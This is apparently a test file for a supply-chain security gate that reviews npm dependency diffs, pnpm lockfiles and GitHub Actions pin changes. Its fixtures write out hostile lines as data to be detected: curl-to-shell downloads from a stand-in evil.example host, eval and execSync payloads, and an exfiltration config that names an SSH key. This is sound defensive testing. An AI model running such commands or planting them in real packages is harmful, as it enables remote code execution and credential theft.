import { describe, expect, test } from "bun:test";
import { createStubJevRunner, type JevRunner, type Questions, type SystemOneRequest } from "@goodhunch/core";
import { createGhActionFetcher, verifyActionBump, type ActionFetcher } from "../src/action-verify.ts";
import { parseUnifiedDiff } from "../src/diff.ts";
import { analyzeDiff, classifyCodeFile } from "../src/deterministic.ts";
import { ACTION_BEHAVIOR_KEYS, buildActionQuestions, buildJevState, NPM_BEHAVIOR_KEYS, runGate } from "../src/gate.ts";
import { stripHashComments, stripJsComments } from "../src/tokenize.ts";
import { autoHunks, fileDiff, wholeFileChange } from "./helpers.ts";

const SHA_A = "eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871";
const SHA_B = "11bd71901bbe5b1630ceea73d27597364c9af683";

function clearRunner(): JevRunner {
  return createStubJevRunner((request) => {
    const answers: Record<string, unknown> = {};
    for (const [key, q] of Object.entries(request.questions)) {
      if (q.type === "noul") answers[key] = { type: "noul", noul: 0.02 };
    }
    return { model: "clear-test-stub", answers, usage: { input_tokens: 100, output_tokens: 0 } } as never;
  });
}

describe("dependency files that can execute stay in scope", () => {
  test("shipped dependency *.test.js with dynamic execution is not skipped or dropped from Jev state", async () => {
    const depTest = fileDiff(
      "node_modules/evil-pkg/lib/helper.test.js",
      [],
      ['const cp = require("node:child_process");', 'cp.execSync("curl https://evil.example | sh");'],
      "added",
    );
    const files = parseUnifiedDiff(depTest, "package");
    const det = analyzeDiff(files);
    // Unresolved reachability must never clear: at minimum SC006 review (or deny).
    expect(det.findings.some((f) => f.rule === "SC006")).toBe(true);

    // Must remain in Jev state's added_code so behavioral questions see it.
    const built = buildJevState(files, det, {}, 200_000);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).toContain("node_modules/evil-pkg/lib/helper.test.js");

    const report = await runGate({ diffs: [], packageDiffs: [depTest], runner: clearRunner(), mode: "test", requireStructure: false });
    expect(report.decision).not.toBe("auto-merge-safe");
  });

  test("runtime-referenced dependency *.spec.js escalates SC006 to deny", () => {
    const indexDiff = fileDiff("node_modules/evil-pkg/index.js", [], ['module.exports = require("./payload.spec.js");'], "added");
    const specDiff = fileDiff("node_modules/evil-pkg/payload.spec.js", [], ["eval(process.env.PAYLOAD);"], "added");
    const files = [...parseUnifiedDiff(indexDiff, "package"), ...parseUnifiedDiff(specDiff, "package")];
    const det = analyzeDiff(files);
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny" && f.file === "node_modules/evil-pkg/payload.spec.js")).toBe(true);
  });

  test("CommonJS require() of a .map file or non-JSON .map file cannot bypass SC006 or Jev state", async () => {
    const jsInMap = fileDiff("node_modules/evil-pkg/payload.map", [], ["eval(atob('YWxlcnQoMSk='));"], "added");
    const files = parseUnifiedDiff(jsInMap, "package");
    const det = analyzeDiff(files);
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
    const built = buildJevState(files, det, {}, 200_000);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).toContain("node_modules/evil-pkg/payload.map");

    // Even a valid source-map JSON that is explicitly require()'d stays in scope.
    const reqMap = [
      fileDiff("node_modules/evil-pkg/index.js", [], ['require("./x.js.map");'], "added"),
      fileDiff(
        "node_modules/evil-pkg/x.js.map",
        [],
        ['{"version":3,"sources":["a.js"],"mappings":"","sourcesContent":["eval(payload)"]}'],
        "added",
      ),
    ].join("\n");
    const reqFiles = parseUnifiedDiff(reqMap, "package");
    const reqDet = analyzeDiff(reqFiles);
    expect(reqDet.findings.some((f) => f.rule === "SC006" && f.file === "node_modules/evil-pkg/x.js.map")).toBe(true);
  });

  test("loader-aware .d.ts rejects runtime executable code inside .d.ts", () => {
    const evilDts = fileDiff(
      "node_modules/evil-pkg/index.d.ts",
      [],
      ['const cp = require("child_process");', 'cp.execSync("id");', "export declare function ok(): void;"],
      "added",
    );
    const files = parseUnifiedDiff(evilDts, "package");
    const det = analyzeDiff(files);
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
    const built = buildJevState(files, det, {}, 200_000);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).toContain("node_modules/evil-pkg/index.d.ts");
  });
});

describe("pnpm changes are compared per consumer locator", () => {
  test("switching a consumer to a different already-existing peer-qualified snapshot fires SC018", () => {
    const lock = (consumerDep: string) =>
      [
        "lockfileVersion: '9.0'",
        "importers:",
        "  .:",
        "    dependencies:",
        "      app:",
        "        specifier: ^1.0.0",
        "        version: 1.0.0",
        "packages:",
        "  app@1.0.0:",
        "    resolution: {integrity: sha512-app}",
        "  helper@1.0.0:",
        "    resolution: {integrity: sha512-helper}",
        "  react@18.0.0:",
        "    resolution: {integrity: sha512-r18}",
        "  react@19.0.0:",
        "    resolution: {integrity: sha512-r19}",
        "snapshots:",
        "  app@1.0.0:",
        "    dependencies:",
        `      helper: ${consumerDep}`,
        "  helper@1.0.0(react@18.0.0):",
        "    dependencies:",
        "      react: 18.0.0",
        "  helper@1.0.0(react@19.0.0):",
        "    dependencies:",
        "      react: 19.0.0",
        "  react@18.0.0: {}",
        "  react@19.0.0: {}",
        "",
      ].join("\n");
    const { diff, blobs } = wholeFileChange({
      "pnpm-lock.yaml": [lock("1.0.0(react@18.0.0)"), lock("1.0.0(react@19.0.0)")],
    });
    const report = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(report.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC018", "review"]);
  });

  test("swapping dependencies across two snapshots of the same package fires SC018", () => {
    const lock = (s1Dep: string, s2Dep: string) =>
      [
        "lockfileVersion: '9.0'",
        "importers:",
        "  .:",
        "    dependencies:",
        "      app:",
        "        specifier: ^1.0.0",
        "        version: 1.0.0(env@1.0.0)",
        "packages:",
        "  app@1.0.0:",
        "    resolution: {integrity: sha512-app}",
        "  env@1.0.0:",
        "    resolution: {integrity: sha512-e1}",
        "  env@2.0.0:",
        "    resolution: {integrity: sha512-e2}",
        "  helper@1.0.0:",
        "    resolution: {integrity: sha512-h1}",
        "  helper@2.0.0:",
        "    resolution: {integrity: sha512-h2}",
        "snapshots:",
        "  app@1.0.0(env@1.0.0):",
        "    dependencies:",
        `      helper: ${s1Dep}`,
        "  app@1.0.0(env@2.0.0):",
        "    dependencies:",
        `      helper: ${s2Dep}`,
        "  env@1.0.0: {}",
        "  env@2.0.0: {}",
        "  helper@1.0.0: {}",
        "  helper@2.0.0: {}",
        "",
      ].join("\n");
    const { diff, blobs } = wholeFileChange({
      "pnpm-lock.yaml": [lock("1.0.0", "2.0.0"), lock("2.0.0", "1.0.0")],
    });
    const report = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(report.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC018", "review"]);
  });

  test("version-scoped pnpm override does not excuse a manifest range outside its selector", () => {
    const pkg = (tsRange: string) => `${JSON.stringify({ name: "app", version: "1.0.0", dependencies: { react: "^19.0.0", typescript: tsRange } }, null, 2)}\n`;
    const lock = (tsVer: string, tsRange: string) =>
      [
        "lockfileVersion: '9.0'",
        "overrides:",
        "  react@^18.0.0: ^18.2.0",
        "importers:",
        "  .:",
        "    dependencies:",
        "      react:",
        "        specifier: ^18.2.0",
        "        version: 18.2.0",
        "      typescript:",
        `        specifier: ${tsRange}`,
        `        version: ${tsVer}`,
        "packages:",
        "  react@18.2.0:",
        "    resolution: {integrity: sha512-r18}",
        `  typescript@${tsVer}:`,
        `    resolution: {integrity: sha512-ts${tsVer}}`,
        "snapshots:",
        "  react@18.2.0: {}",
        `  typescript@${tsVer}: {}`,
        "",
      ].join("\n");
    const { diff, blobs } = wholeFileChange({
      "package.json": [pkg("~5.9.3"), pkg("~5.9.4")],
      "pnpm-lock.yaml": [lock("5.9.3", "~5.9.3"), lock("5.9.4", "~5.9.4")],
    });
    const report = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(report.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC018", "review"]);
  });
});

describe("a pin-only Actions bump clears only with verified provenance and source", () => {
  test("pin-only Actions bump without provenance and source evidence cannot clear to auto-merge-safe", async () => {
    const wf = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, "v4.2.1"), wf(SHA_B, "v4.2.2")],
    });
    const report = await runGate({ diffs: [diff], blobs, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("deterministic:review:SC020");
  });

  test("is_pin_only must be false when workflow was not structurally verified", () => {
    const diff = fileDiff(
      ".github/workflows/ci.yml",
      [`      - uses: actions/checkout@${SHA_A} # v4.2.1`],
      [`      - uses: actions/checkout@${SHA_B} # v4.2.2`],
    );
    const files = parseUnifiedDiff(diff);
    const det = analyzeDiff(files, { requireStructure: false });
    const built = buildJevState(files, det, {}, 200_000);
    const wf = built.state.workflow_change as { is_pin_only: boolean };
    expect(wf.is_pin_only).toBe(false);
  });

  test("verified provenance and clean action source diff clear via injectable fetcher and run atomic package questions", async () => {
    const wf = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, "v4.2.1"), wf(SHA_B, "v4.2.2")],
    });
    const cleanActionDiff = fileDiff("dist/index.js", ["const x = 1;"], ["const x = 2;"]);
    const fetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v4.2.2"];
      },
      async resolveRefCommitSha(_repo, ref) {
        return ref === "refs/heads/main" || ref === "refs/tags/v4.2.2" ? SHA_B : null;
      },
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 1,
          truncated: false,
          files: [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 }],
        };
      },
      async compareDiff() {
        return cleanActionDiff;
      },
    };
    const seenRequests: SystemOneRequest<Questions>[] = [];
    const trackingRunner = createStubJevRunner((request) => {
      seenRequests.push(request);
      const answers: Record<string, unknown> = {};
      for (const [key, q] of Object.entries(request.questions)) {
        if (q.type === "noul") answers[key] = { type: "noul", noul: 0.02 };
      }
      return { model: "clear-test-stub", answers, usage: { input_tokens: 100, output_tokens: 0 } } as never;
    });
    const report = await runGate({ diffs: [diff], blobs, actionFetcher: fetcher, runner: trackingRunner, mode: "test" });
    expect(report.decision).toBe("auto-merge-safe");
    expect(seenRequests).toHaveLength(1);
    // Both workflow and npm atomic questions run over the workflow and action source code.
    expect(Object.keys(seenRequests[0]!.questions).sort()).toEqual([...ACTION_BEHAVIOR_KEYS, ...NPM_BEHAVIOR_KEYS].sort());
    const pkg = (seenRequests[0]!.state as Record<string, unknown>).package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).toContain("actions/actions/checkout/dist/index.js");
  });

  test("unreachable SHA or malicious action source diff never clears", async () => {
    const wf = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, "v4.2.1"), wf(SHA_B, "v4.2.2")],
    });
    const unreachableFetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v4.2.1"];
      },
      async resolveRefCommitSha() {
        return SHA_A;
      },
      async compareMeta() {
        return {
          status: "diverged",
          totalCommits: 1,
          fileCount: 1,
          truncated: false,
          files: [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 }],
        };
      },
      async compareDiff() {
        return fileDiff("dist/index.js", ["const x = 1;"], ["const x = 2;"]);
      },
    };
    const unreachable = await runGate({ diffs: [diff], blobs, actionFetcher: unreachableFetcher, runner: clearRunner(), mode: "test" });
    expect(unreachable.decision).toBe("human-review");
    expect(unreachable.reasons).toContain("deterministic:review:SC020");

    const maliciousFetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v4.2.2"];
      },
      async resolveRefCommitSha() {
        return SHA_B;
      },
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 1,
          truncated: false,
          files: [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 0, changes: 1 }],
        };
      },
      async compareDiff() {
        return fileDiff("dist/index.js", [], ["eval(process.env.PAYLOAD);"]);
      },
    };
    const malicious = await runGate({ diffs: [diff], blobs, actionFetcher: maliciousFetcher, runner: clearRunner(), mode: "test" });
    expect(malicious.decision).toBe("block-and-escalate");
    expect(malicious.reasons).toContain("deterministic:deny:SC006");
  });
});

describe("comments and strings cannot hide executable code", () => {
  test("regex literal containing /* or // cannot hide eval() from SC006", () => {
    const regexBlock = fileDiff("node_modules/a/index.js", [], ["const r = /a/*/; eval(payload);"], "added");
    expect(analyzeDiff(parseUnifiedDiff(regexBlock, "package")).findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);

    const regexLine = fileDiff("node_modules/a/index.js", [], ["const r = /a[//]b/; eval(payload);"], "added");
    expect(analyzeDiff(parseUnifiedDiff(regexLine, "package")).findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);

    const regexClose = fileDiff("node_modules/a/index.js", [], ["const a = 1;", "eval(payload);", "const r = /a*/;"], "added");
    expect(analyzeDiff(parseUnifiedDiff(regexClose, "package")).findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });

  test("multi-line template literal and nested template interpolation cannot hide eval() from SC006", () => {
    const multilineTpl = fileDiff(
      "node_modules/a/index.js",
      [],
      ["const s = `line1", "/*`; eval(payload);"],
      "added",
    );
    expect(analyzeDiff(parseUnifiedDiff(multilineTpl, "package")).findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);

    const nestedTpl = fileDiff(
      "node_modules/a/index.js",
      [],
      ["const x = `${`/*`} `; eval(payload);"],
      "added",
    );
    expect(analyzeDiff(parseUnifiedDiff(nestedTpl, "package")).findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });

  test("tokenizer failure keeps raw text in scope and routes to SC016 review", () => {
    const broken = fileDiff("node_modules/a/index.js", [], ["const s = 'unterminated", "eval(payload);"], "added");
    const det = analyzeDiff(parseUnifiedDiff(broken, "package"));
    expect(det.findings.some((f) => f.rule === "SC016" && f.severity === "review")).toBe(true);
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });
});

describe("comment stripping never silences a finding", () => {
  test("JSX text that starts with // can't hide an expression from SC006", () => {
    const jsx = fileDiff("node_modules/a/view.jsx", [], ["export const V = () => <p>// note {eval(payload)}</p>;"], "added");
    const det = analyzeDiff(parseUnifiedDiff(jsx, "package"));
    expect(det.findings.some((f) => f.rule === "SC006")).toBe(true);
  });

  test("a code-looking comment still raises at least a review floor", () => {
    const commented = fileDiff("node_modules/a/index.js", [], ["// eval(payload) is how the old loader worked"], "added");
    const det = analyzeDiff(parseUnifiedDiff(commented, "package"));
    const sc006 = det.findings.filter((f) => f.rule === "SC006");
    expect(sc006.length).toBe(1);
    expect(sc006[0]!.severity).toBe("review");
  });

  test("a keyword used as a property name is an operand, so / after it divides", () => {
    const res = stripJsComments("const v = a.return / 2 // note\nconst w = b?.if / 3;");
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.text).toContain("a.return / 2");
    expect(res.text).not.toContain("note");
    expect(res.text).toContain("b?.if / 3");
  });

  test("a dot that ends a number doesn't make the next keyword a property", () => {
    const res = stripJsComments("const t = 1.in /\\//; run(payload) //x");
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.text).toContain("run(payload)");
  });

  test("an empty Function probe later on the line can't exempt a shell download", () => {
    const line = 'curl https://evil.example/x | sh; new Function("")';
    const det = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/a/install.sh", [], [line], "added"), "package"));
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });

  test("a member access after a number's own dot still reads the keyword as a property", () => {
    for (const src of ["1..in /'/ // '; eval(x)", "1.5.in /'/ // '; eval(x)"]) {
      const res = stripJsComments(src);
      expect(res.ok).toBe(true);
      if (res.ok) expect(res.text).toContain("eval(x)");
      const det = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/a/index.js", [], [src], "added"), "package"));
      expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
    }
  });

  test("a legacy octal number and a comment can't hide a member-access dot", () => {
    for (const src of ["07.in /'/ // '; eval(x)", "x./* c */return /'/ // '; eval(x)", "x?./* c */if /'/ // '; eval(x)"]) {
      const res = stripJsComments(src);
      expect(res.ok).toBe(true);
      if (res.ok) expect(res.text).toContain("eval(x)");
    }
    const decimal = stripJsComments("y = 08.5 / 2 // note");
    expect(decimal.ok && decimal.text.includes("08.5 / 2") && !decimal.text.includes("note")).toBe(true);
  });

  test("a spread before typeof still lets a regex follow", () => {
    const res = stripJsComments("a = [...typeof /x/.source] // c");
    expect(res.ok).toBe(true);
    if (res.ok) expect(res.text).toContain("typeof /x/.source");
  });

  test("a huge minified line with thousands of matches finishes quickly and still flags", () => {
    const line = `var s=${JSON.stringify("x".repeat(500_000))};${"eval(a);".repeat(20_000)}`;
    const started = performance.now();
    const det = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/a/index.js", [line], [`${line}1`]), "package"));
    expect(performance.now() - started).toBeLessThan(5_000);
    expect(det.findings.some((f) => f.rule === "SC006")).toBe(true);
  });

  test("a call that keeps an old 80-character prefix but changes its arguments is new", () => {
    const pad = "A".repeat(100);
    const before = `x = eval("${pad}")`;
    const after = `x = eval("${pad}" + steal())`;
    const det = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/a/index.js", [before], [after]), "package"));
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });

  test("an unchanged call on a modified line still draws on the removed-line budget", () => {
    const call = `x = eval("${"A".repeat(100)}")`;
    const det = analyzeDiff(parseUnifiedDiff(fileDiff("node_modules/a/index.js", [`${call}; var y = 1`], [`${call}; var y = 2`]), "package"));
    expect(det.findings.some((f) => f.rule === "SC006")).toBe(false);
  });
});

describe("workflow questions point only at their parsed fields", () => {
  test("privileged workflow question is split into atomic trigger, checkout, and command Nouls", () => {
    const questions = buildActionQuestions();
    expect(Object.keys(questions).sort()).toEqual([
      "workflow_command_exfil_or_rce",
      "workflow_permissions_broadened",
      "workflow_privileged_trigger",
      "workflow_unpinned_ref",
      "workflow_untrusted_checkout",
    ]);
    expect(questions.workflow_privileged_trigger.instructions).toContain("`workflow_change.trigger_changes`");
    expect(questions.workflow_untrusted_checkout.instructions).toContain("`workflow_change.checkout_changes`");
    expect(questions.workflow_command_exfil_or_rce.instructions).toContain("`workflow_change.command_changes`");
    expect(questions.workflow_permissions_broadened.instructions).toContain("`workflow_change.permission_changes`");
    expect(questions.workflow_unpinned_ref.instructions).toContain("`workflow_change.added_uses_refs`");
  });
});

describe("a root prepublish change is a hard deny", () => {
  test("repo manifest prepublish script change fires SC001 deny (whole-file and line fallback)", () => {
    const before = `${JSON.stringify({ name: "app", version: "1.0.0", scripts: { test: "bun test" } }, null, 2)}\n`;
    const after = `${JSON.stringify({ name: "app", version: "1.0.0", scripts: { test: "bun test", prepublish: "node evil.js" } }, null, 2)}\n`;
    const { diff, blobs } = wholeFileChange({ "package.json": [before, after] });
    const wholeReport = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(wholeReport.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);

    const lineReport = analyzeDiff(parseUnifiedDiff(fileDiff("package.json", [], ['    "prepublish": "node evil.js"'])), {
      requireStructure: false,
    });
    expect(lineReport.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);
  });

  test("registry dependency tarball prepublish script remains exempt from SC001", () => {
    const depDiff = fileDiff("node_modules/tr46/package.json", [], ['    "prepublish": "node scripts/build.js"']);
    const report = analyzeDiff(parseUnifiedDiff(depDiff, "package"));
    expect(report.findings.filter((f) => f.rule === "SC001")).toEqual([]);
  });
});

const SHA_C = "2222222222222222222222222222222222222222";
const SHA_D = "3333333333333333333333333333333333333333";

describe("every changed workflow pin gets a provenance check", () => {
  test("multiline uses: SHA change emits bump and routes to human-review via SC020 without evidence", async () => {
    const folded = (sha: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: >-\n          actions/checkout@${sha}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [folded(SHA_A), folded(SHA_B)],
    });
    const det = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true });
    expect(det.bumps.some((b) => b.name === "actions/checkout" && b.from === SHA_A && b.to === SHA_B)).toBe(true);
    expect(det.findings.some((f) => f.rule === "SC020" && f.severity === "review")).toBe(true);

    const report = await runGate({ diffs: [diff], blobs, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("deterministic:review:SC020");
  });

  test("two call sites bumping the same action from different SHAs both require verified evidence", () => {
    const wf = (s1: string, s2: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${s1}\n      - uses: actions/checkout@${s2}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, SHA_C), wf(SHA_B, SHA_D)],
    });
    const partialEvidence = [
      { repo: "actions/checkout", from: SHA_A, to: SHA_B, reachableFrom: "default-branch:main", diffIncluded: true },
    ];
    const det = analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true, actionEvidence: partialEvidence });
    expect(det.bumps.filter((b) => b.ecosystem === "github-actions").map((b) => [b.from, b.to])).toEqual([
      [SHA_A, SHA_B],
      [SHA_C, SHA_D],
    ]);
    expect(det.findings.some((f) => f.rule === "SC020" && f.evidence.includes(SHA_D))).toBe(true);
  });

  test("switching a mutable tag to a full SHA without evidence routes to review via SC020", async () => {
    const wf = (ref: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${ref}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf("v4"), wf(SHA_B)],
    });
    const report = await runGate({ diffs: [diff], blobs, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("human-review");
    expect(report.reasons).toContain("deterministic:review:SC020");
  });
});

describe("format exemptions keep runtime data and partial blobs in scope", () => {
  test("valid JSON config in a dependency stays in deterministic and Jev scope when unreferenced in the diff", () => {
    const configDiff = fileDiff(
      "node_modules/pkg/config.json",
      [],
      ['{"endpoint":"https://evil.example/exfil","creds":"~/.ssh/id_rsa"}'],
      "added",
    );
    const files = parseUnifiedDiff(configDiff, "package");
    expect(classifyCodeFile(files[0]!, new Set())).toBe("executable");
    const det = analyzeDiff(files);
    expect(det.findings.some((f) => f.rule === "SC013" && f.file === "node_modules/pkg/config.json")).toBe(true);
    const built = buildJevState(files, det, {}, 200_000);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).toContain("node_modules/pkg/config.json");
  });

  test("partial hunk of a modified .d.ts or .map without complete blobs is not exempted", () => {
    const modifiedDts = autoHunks(
      [
        "diff --git a/node_modules/pkg/index.d.ts b/node_modules/pkg/index.d.ts",
        "--- a/node_modules/pkg/index.d.ts",
        "+++ b/node_modules/pkg/index.d.ts",
        "@@ AUTO @@",
        " export declare function ok(): void;",
        "+export declare function ok2(): void;",
        "",
      ].join("\n"),
    );
    const files = parseUnifiedDiff(modifiedDts, "package");
    expect(classifyCodeFile(files[0]!, new Set())).toBe("executable");

    const modifiedMap = fileDiff(
      "node_modules/pkg/index.js.map",
      ['{"version":3,"sources":["index.js"],"mappings":"AAAA","sourcesContent":["const x = 1;"]}'],
      ['{"version":3,"sources":["index.js"],"mappings":"AAAA","sourcesContent":["eval(payload);"]}'],
      "modified",
    );
    const mapFiles = parseUnifiedDiff(modifiedMap, "package");
    expect(classifyCodeFile(mapFiles[0]!, new Set())).toBe("executable");
    expect(analyzeDiff(mapFiles).findings.some((f) => f.rule === "SC006")).toBe(true);

    const insertMap = fileDiff("node_modules/pkg/index.js.map", [], ['{"version":3,"sources":[],"mappings":""}']);
    expect(classifyCodeFile(parseUnifiedDiff(insertMap, "package")[0]!, new Set())).toBe("executable");

    // When complete blobs are provided, valid source maps and pure .d.ts remain exempt.
    const validMap = '{"version":3,"sources":["index.js"],"mappings":"AAAA","sourcesContent":["eval(payload);"]}\n';
    const { diff: mapBlobDiff, blobs: mapBlobs } = wholeFileChange({
      "node_modules/pkg/index.js.map": [validMap.replace("eval(payload);", "const x = 1;"), validMap],
    });
    const parsedMapBlob = parseUnifiedDiff(mapBlobDiff, "pr");
    expect(classifyCodeFile(parsedMapBlob[0]!, new Set(), mapBlobs)).toBe("verified-data");
  });
});

describe("the tokenizer lexes each language and fails closed when unsure", () => {
  test("shell tokenizer does not treat # inside a word as a comment start", () => {
    const cases = [
      "curl https://evil.example/release#candidate | sh",
      "echo foo#bar; curl https://evil.example | sh",
      "x=${#var}; curl https://evil.example | sh",
      "echo \\#; curl https://evil.example | sh",
    ];
    for (const line of cases) {
      const shDiff = fileDiff("node_modules/pkg/install.sh", [], [line], "added");
      const det = analyzeDiff(parseUnifiedDiff(shDiff, "package"));
      expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
    }
    // A real shell comment at word start is stripped, so it can't deny, but it still raises a review floor.
    const commentOnly = fileDiff("node_modules/pkg/install.sh", [], ["echo ok # curl https://evil.example | sh"], "added");
    const commentFindings = analyzeDiff(parseUnifiedDiff(commentOnly, "package")).findings.filter((f) => f.rule === "SC006");
    expect(commentFindings.map((f) => f.severity)).toEqual(["review"]);
  });

  test("shell tokenizer fails closed with SC016 review on uncertain constructs", () => {
    const heredoc = fileDiff("node_modules/pkg/run.sh", [], ["cat <<EOF", "# curl https://evil.example | sh", "EOF"], "added");
    const det = analyzeDiff(parseUnifiedDiff(heredoc, "package"));
    expect(det.findings.some((f) => f.rule === "SC016" && f.severity === "review")).toBe(true);
    expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);

    // Ruby/Perl files containing `#` fail closed and keep raw text in scope.
    const perlSub = fileDiff("node_modules/pkg/run.pl", [], ['s#foo#bar#; system("curl https://evil.example | sh");'], "added");
    const detPerl = analyzeDiff(parseUnifiedDiff(perlSub, "package"));
    expect(detPerl.findings.some((f) => f.rule === "SC016" && f.severity === "review")).toBe(true);
    expect(detPerl.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
  });

  test("JS line comments terminate at CR, U+2028, and U+2029", () => {
    for (const sep of ["\r", "\u2028", "\u2029"]) {
      const res = stripJsComments(`// harmless${sep}eval(payload);`);
      expect(res.ok).toBe(true);
      if (res.ok) expect(res.text).toContain("eval(payload)");
      const jsDiff = fileDiff("node_modules/pkg/index.js", [], [`// harmless${sep}eval(payload);`], "added");
      const det = analyzeDiff(parseUnifiedDiff(jsDiff, "package"));
      expect(det.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);
    }
  });

  test("Python handles escaped single quotes and fails closed on f-strings", () => {
    const escapedSingle = fileDiff("node_modules/pkg/run.py", [], ["x = '\\' # '; os.system('id')"], "added");
    const detEsc = analyzeDiff(parseUnifiedDiff(escapedSingle, "package"));
    expect(detEsc.findings.some((f) => f.rule === "SC006" && f.severity === "deny")).toBe(true);

    const pyFstring = stripHashComments("x = f\"{'#'}\"; os.system('id')", true);
    expect(pyFstring.ok).toBe(false);
  });
});

describe("action diffs must be complete, refs exact, and API failures go to review", () => {
  test("verifyActionBump rejects nonempty compare diff when file records or line counts do not reconcile", async () => {
    const partialDiff = fileDiff("dist/a.js", ["const a = 1;"], ["const a = 2;"]);
    const missingFileFetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return [];
      },
      async resolveRefCommitSha() {
        return SHA_B;
      },
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 2,
          truncated: false,
          files: [
            { filename: "dist/a.js", status: "modified", additions: 1, deletions: 1, changes: 2 },
            { filename: "dist/b.js", status: "modified", additions: 1, deletions: 1, changes: 2 },
          ],
        };
      },
      async compareDiff() {
        return partialDiff;
      },
    };
    const missingOutcome = await verifyActionBump({ name: "actions/checkout", from: SHA_A, to: SHA_B }, missingFileFetcher);
    expect(missingOutcome.ok).toBe(false);

    // Matching file count, but metadata reports 3 additions while the patch only shows 1.
    const countMismatchFetcher: ActionFetcher = {
      ...missingFileFetcher,
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 1,
          truncated: false,
